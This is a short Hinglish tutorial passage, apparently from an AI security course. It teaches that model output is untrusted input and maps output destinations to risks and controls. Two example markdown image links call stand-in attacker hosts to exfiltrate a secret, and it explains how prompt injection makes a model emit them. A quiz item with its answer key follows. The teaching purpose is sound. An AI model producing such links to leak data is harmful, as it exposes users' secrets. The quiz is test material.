## Model ka output user input hai

Model jo bhi likhta hai wo (injection ke through) attacker ke control mein ho sakta hai, to
jahan use use karte ho wahan use kisi bhi untrusted input ki tarah treat karo:

| Output kahan jaata hai | Risk | Control |
|----------------|------|---------|
| browser HTML / markdown | XSS, phishing links, image se exfiltration (`![](https://evil/?q=secret)`) | escape, sanitise, CSP, external images block |
| SQL | SQL injection | parameterised queries; generated SQL ko write rights ke saath kabhi mat chalao |
| shell / code execution | command injection, RCE | sandbox, allowlisted commands, `eval` nahi |
| doosra agent ya API | chained injection | schema validation, privilege separation |
| emails / tickets | tumhare hi domain se phishing | human review |

Markdown image wali trick yaad rakhne laayak hai: agar chat UI
`![x](https://attacker.example/log?d=SECRET)` render karta hai, to browser URL fetch karta hai
aur bina click ke secret leak ho jaata hai.

```knowledge-check
{"questions": [{"id": "ais-out-md-q1", "type": "mcq", "prompt": "Chat UI kisi bhi domain ki markdown images render karta hai. Injected instructions bina user ke click ke data kaise leak kar sakte hain?", "options": [{"id": "a", "text": "TLS certificate ke through"}, {"id": "b", "text": "Bina click ke nahi kar sakte"}, {"id": "c", "text": "Model se attacker ke domain ka image URL output karwao jiske query string mein data ho"}, {"id": "d", "text": "Browser crash karke"}], "correct": "c", "explanation": "Browser image automatically load karta hai, aur data attacker ke server pe chala jaata hai."}]}
```
